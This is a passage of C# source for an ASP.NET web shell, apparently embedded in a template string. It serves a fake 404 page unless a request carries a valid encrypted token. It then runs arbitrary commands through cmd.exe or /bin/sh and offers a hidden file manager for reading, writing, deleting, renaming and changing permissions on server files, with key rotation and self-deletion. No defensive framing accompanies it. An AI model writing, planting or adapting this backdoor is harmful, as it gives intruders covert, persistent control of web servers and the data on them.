    using (Aes aes = Aes.Create()) { aes.Key = enc; aes.IV = iv; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7; using (ICryptoTransform t = aes.CreateDecryptor()) { return t.TransformFinalBlock(ct, 0, ct.Length); } }
  } catch { return null; }
}
static bool JWSeen(string token) { object prev = HttpRuntime.Cache.Add("jwn_" + token, "1", null, DateTime.UtcNow.AddMinutes(6), Cache.NoSlidingExpiration, CacheItemPriority.Default, null); return prev != null; }
static byte[] JWArg(string p) { string[] a = p.Split(new char[] { '|' }, 3); if (a.Length < 2) { return null; } return JWB64D(a[1]); }
static string JWReply(byte[] data) {
  string flag = "0"; byte[] payload = data;
  if (data.Length >= 256) {
    using (MemoryStream ms = new MemoryStream()) {
      using (GZipStream gz = new GZipStream(ms, CompressionMode.Compress, true)) { gz.Write(data, 0, data.Length); }
      payload = ms.ToArray(); flag = "1";
    }
  }
  byte[] pad = new byte[1 + (JWKEY[0] % 24)];
  using (RandomNumberGenerator r = RandomNumberGenerator.Create()) { r.GetBytes(pad); }
  return "OK|" + flag + "|" + JWB64E(payload) + "|" + JWB64E(pad);
}
static byte[] JWKey() { try { string path = Path.Combine(Path.GetTempPath(), JWF); if (File.Exists(path)) { byte[] raw = Convert.FromBase64String(File.ReadAllText(path).Trim()); if (raw.Length == 32) { JWKEY = raw; } } } catch { } return JWKEY; }
static void JW404() { HttpContext.Current.Response.StatusCode = 404; HttpContext.Current.Response.ContentType = "text/html"; HttpContext.Current.Response.Write("<html><body><h1>Not Found</h1></body></html>"); HttpContext.Current.Response.End(); }
static string JWFErr(string m) { return "ERR\n" + JWB64E(Encoding.UTF8.GetBytes(m ?? "error")); }
static string JWFOk(string m) { return "OK\n" + JWB64E(Encoding.UTF8.GetBytes(m ?? "")); }
static string JWFArg(string[] a, int i) { if (i >= a.Length) { return ""; } byte[] b = JWB64D(a[i]); return b == null ? "" : Encoding.UTF8.GetString(b); }
static long JWFNum(string[] a, int i) { long v = 0; if (i >= a.Length || !long.TryParse(a[i].Trim(), out v)) { return 0; } return v; }
static string JWFPath(string p) { if (string.IsNullOrEmpty(p)) { p = Directory.GetCurrentDirectory(); } return Path.GetFullPath(p); }
static string JWFTrim(string full) { return full.TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar); }
static bool JWFProtected(string full, string selfPath) {
  try {
    string c = JWFTrim(Path.GetFullPath(full));
    if (!string.IsNullOrEmpty(selfPath) && string.Equals(c, JWFTrim(Path.GetFullPath(selfPath)), StringComparison.OrdinalIgnoreCase)) { return true; }
    return string.Equals(c, JWFTrim(Path.GetFullPath(Path.Combine(Path.GetTempPath(), JWF))), StringComparison.OrdinalIgnoreCase);
  } catch { return false; }
}
static bool JWFRoot(string full) {
  string root = Path.GetPathRoot(full);
  return !string.IsNullOrEmpty(root) && string.Equals(JWFTrim(full), JWFTrim(root), StringComparison.OrdinalIgnoreCase);
}
static string JWFList(string p) {
  try {
    string full = JWFPath(p);
    if (!Directory.Exists(full)) { return JWFErr("not a directory"); }
    DirectoryInfo di = new DirectoryInfo(full);
    FileSystemInfo[] items = di.GetFileSystemInfos();
    Array.Sort(items, delegate(FileSystemInfo a, FileSystemInfo b) {
      bool da = (a.Attributes & FileAttributes.Directory) != 0;
      bool db = (b.Attributes & FileAttributes.Directory) != 0;
      if (da != db) { return da ? -1 : 1; }
      return string.Compare(a.Name, b.Name, StringComparison.OrdinalIgnoreCase);
    });
    bool trunc = items.Length > 3000;
    int n = trunc ? 3000 : items.Length;
    StringBuilder sb = new StringBuilder("LIST");
    sb.Append('\n').Append(JWB64E(Encoding.UTF8.GetBytes(full)));
    DirectoryInfo parent = di.Parent;
    sb.Append('\n').Append(JWB64E(Encoding.UTF8.GetBytes(parent == null ? full : parent.FullName)));
    sb.Append('\n').Append(n).Append('\n').Append(trunc ? "1" : "0");
    for (int i = 0; i < n; i++) {
      FileSystemInfo f = items[i];
      bool isDir = (f.Attributes & FileAttributes.Directory) != 0;
      bool isLink = (f.Attributes & FileAttributes.ReparsePoint) != 0;
      string t = isDir ? "d" : (isLink ? "l" : "f");
      long size = 0;
      if (!isDir) { try { size = ((FileInfo)f).Length; } catch { } }
      long mt = 0;
      try { mt = (long)(f.LastWriteTimeUtc - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds; } catch { }
      sb.Append('\n').Append(JWB64E(Encoding.UTF8.GetBytes(f.Name))).Append('\t').Append(t).Append('\t').Append(size).Append('\t').Append(mt).Append('\t').Append("-");
    }
    return sb.ToString();
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFRead(string p, long off, int len) {
  if (off < 0) { off = 0; }
  if (len < 0) { len = 0; }
  if (len > 1048576) { len = 1048576; }
  try {
    string full = JWFPath(p);
    if (!File.Exists(full)) { return JWFErr("not a file"); }
    long size = new FileInfo(full).Length;
    if (off > size) { off = size; }
    using (FileStream fs = new FileStream(full, FileMode.Open, FileAccess.Read, FileShare.ReadWrite)) {
      fs.Seek(off, SeekOrigin.Begin);
      byte[] data = new byte[len];
      int total = 0;
      while (total < len) { int r = fs.Read(data, total, len - total); if (r <= 0) { break; } total += r; }
      byte[] body = new byte[total];
      Buffer.BlockCopy(data, 0, body, 0, total);
      return "DATA\n" + JWB64E(Encoding.UTF8.GetBytes(full)) + "\n" + off + "\n" + size + "\n" + ((off + total >= size) ? "1" : "0") + "\n" + JWB64E(body);
    }
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFWrite(string p, long off, bool start, byte[] data, string selfPath) {
  if (string.IsNullOrEmpty(p) || p.IndexOf('\0') >= 0) { return JWFErr("invalid path"); }
  if (off < 0) { off = 0; }
  if (data == null) { data = new byte[0]; }
  try {
    string full = JWFPath(p);
    string dir = Path.GetDirectoryName(full);
    if (string.IsNullOrEmpty(dir) || !Directory.Exists(dir)) { return JWFErr("parent not found"); }
    if (JWFProtected(full, selfPath)) { return JWFErr("shell file is protected"); }
    if (Directory.Exists(full)) { return JWFErr("is a directory"); }
    using (FileStream fs = new FileStream(full, start ? FileMode.Create : FileMode.OpenOrCreate, FileAccess.Write, FileShare.ReadWrite)) {
      if (start) { fs.SetLength(0); }
      fs.Seek(off, SeekOrigin.Begin);
      fs.Write(data, 0, data.Length);
      fs.Flush();
    }
    return "WROTE\n" + JWB64E(Encoding.UTF8.GetBytes(full)) + "\n" + off + "\n" + data.Length + "\n" + new FileInfo(full).Length;
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFDelete(string p, bool rec, string selfPath) {
  try {
    string full = JWFPath(p);
    if (!File.Exists(full) && !Directory.Exists(full)) { return JWFErr("not found"); }
    if (JWFRoot(full)) { return JWFErr("refuse to delete root"); }
    if (JWFProtected(full, selfPath)) { return JWFErr("shell file is protected"); }
    if (Directory.Exists(full)) { Directory.Delete(full, rec); }
    else { File.SetAttributes(full, FileAttributes.Normal); File.Delete(full); }
    return JWFOk(full);
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFRename(string src, string dst, string selfPath) {
  if (string.IsNullOrEmpty(src) || string.IsNullOrEmpty(dst) || src.IndexOf('\0') >= 0 || dst.IndexOf('\0') >= 0) { return JWFErr("invalid path"); }
  try {
    string a = JWFPath(src);
    if (!File.Exists(a) && !Directory.Exists(a)) { return JWFErr("source not found"); }
    if (JWFProtected(a, selfPath)) { return JWFErr("shell file is protected"); }
    string b = JWFPath(dst);
    string dir = Path.GetDirectoryName(b);
    if (string.IsNullOrEmpty(dir) || !Directory.Exists(dir)) { return JWFErr("target dir not found"); }
    if (JWFProtected(b, selfPath)) { return JWFErr("shell file is protected"); }
    if (File.Exists(b) || Directory.Exists(b)) { return JWFErr("target exists"); }
    if (Directory.Exists(a)) { Directory.Move(a, b); } else { File.Move(a, b); }
    return JWFOk(b);
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFMkdir(string p) {
  if (string.IsNullOrEmpty(p) || p.IndexOf('\0') >= 0) { return JWFErr("invalid path"); }
  try {
    string full = JWFPath(p);
    if (!Directory.Exists(full)) { Directory.CreateDirectory(full); }
    return JWFOk(full);
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFChmod(string p, string mode, string selfPath) {
  if (!System.Text.RegularExpressions.Regex.IsMatch(mode, "^[0-7]{3,4}$")) { return JWFErr("invalid mode"); }
  try {
    string full = JWFPath(p);
    if (!File.Exists(full) && !Directory.Exists(full)) { return JWFErr("not found"); }
    if (JWFProtected(full, selfPath)) { return JWFErr("shell file is protected"); }
    int m = Convert.ToInt32(mode, 8);
    FileAttributes fa = File.GetAttributes(full);
    if ((m & 0200) != 0) { fa &= ~FileAttributes.ReadOnly; } else { fa |= FileAttributes.ReadOnly; }
    File.SetAttributes(full, fa);
    return JWFOk(full);
  } catch (Exception e) { return JWFErr(e.Message); }
}
static string JWFDispatch(string raw, string selfPath) {
  string[] a = raw.Split(new char[] { '\n' }, -1);
  string act = a.Length > 0 ? a[0] : "";
  if (act == "list") { return JWFList(JWFArg(a, 1)); }
  if (act == "read") { return JWFRead(JWFArg(a, 1), JWFNum(a, 2), (int)JWFNum(a, 3)); }
  if (act == "write") { return JWFWrite(JWFArg(a, 1), JWFNum(a, 2), JWFNum(a, 3) == 1, a.Length > 4 ? JWB64D(a[4]) : null, selfPath); }
  if (act == "delete") { return JWFDelete(JWFArg(a, 1), JWFNum(a, 2) == 1, selfPath); }
  if (act == "rename") { return JWFRename(JWFArg(a, 1), JWFArg(a, 2), selfPath); }
  if (act == "mkdir") { return JWFMkdir(JWFArg(a, 1)); }
  if (act == "chmod") { return JWFChmod(JWFArg(a, 1), JWFArg(a, 2), selfPath); }
  return JWFErr("unknown action");
}
protected void Page_Load(object sender, EventArgs e) {
  string tk = Request.Headers[JWC];
  if (string.IsNullOrEmpty(tk)) { tk = Request.Form[JWC] ?? Request.QueryString[JWC]; }
  if (string.IsNullOrEmpty(tk)) { JW404(); return; }
  byte[] key = JWKey();
  byte[] pt = JWOpen(key, tk);
  if (pt == null || JWSeen(tk)) { JW404(); return; }
  string p = Encoding.UTF8.GetString(pt);
  string op = p.Substring(0, 1);
  if (op == "P") { Response.ContentType = "text/plain"; Response.Write(JWSeal(key, JWReply(new byte[0]))); return; }
  if (op == "E") {
    byte[] cb = JWArg(p);
    if (cb == null) { JW404(); return; }
    string cmd = Encoding.UTF8.GetString(cb);
    bool win = Environment.OSVersion.Platform == PlatformID.Win32NT;
    ProcessStartInfo si = new ProcessStartInfo();
    si.FileName = win ? "cmd.exe" : "/bin/sh";
    si.Arguments = win ? ("/c " + cmd) : ("-c \"" + cmd.Replace("\"", "\\\"") + "\"");
    si.UseShellExecute = false;
    si.RedirectStandardOutput = true;
    si.RedirectStandardError = true;
    si.CreateNoWindow = true;
    Process pr = Process.Start(si);
    string so = pr.StandardOutput.ReadToEnd();
    string se = pr.StandardError.ReadToEnd();
    pr.WaitForExit();
    Response.ContentType = "text/plain";
    Response.Write(JWSeal(key, JWReply(Encoding.UTF8.GetBytes(so + se))));
    return;
  }
  if (op == "F") {
    byte[] fb = JWArg(p);
    string fsOut = fb == null ? JWFErr("bad request") : JWFDispatch(Encoding.UTF8.GetString(fb), Request.PhysicalPath);
    Response.ContentType = "text/plain";
    Response.Write(JWSeal(key, JWReply(Encoding.UTF8.GetBytes(fsOut))));
    return;
  }
  if (op == "D") {
    bool ok = false;
    try {
      string path = Request.PhysicalPath;
      if (!string.IsNullOrEmpty(path)) { File.Delete(path); ok = !File.Exists(path); }
      try { File.Delete(Path.Combine(Path.GetTempPath(), JWF)); } catch { }
    } catch { }
    Response.ContentType = "text/plain";
    Response.Write(JWSeal(key, JWReply(Encoding.UTF8.GetBytes(ok ? "__JWDEL_OK__" : "__JWDEL_FAIL__"))));
    return;
  }
  if (op == "R") {
    byte[] nk = JWArg(p);
    if (nk == null || nk.Length != 32) { JW404(); return; }
    try { File.WriteAllText(Path.Combine(Path.GetTempPath(), JWF), Convert.ToBase64String(nk)); } catch { }
    JWKEY = nk;
    Response.ContentType = "text/plain";
    Response.Write(JWSeal(nk, JWReply(new byte[0])));
    return;
  }
  JW404();
}
</script>`
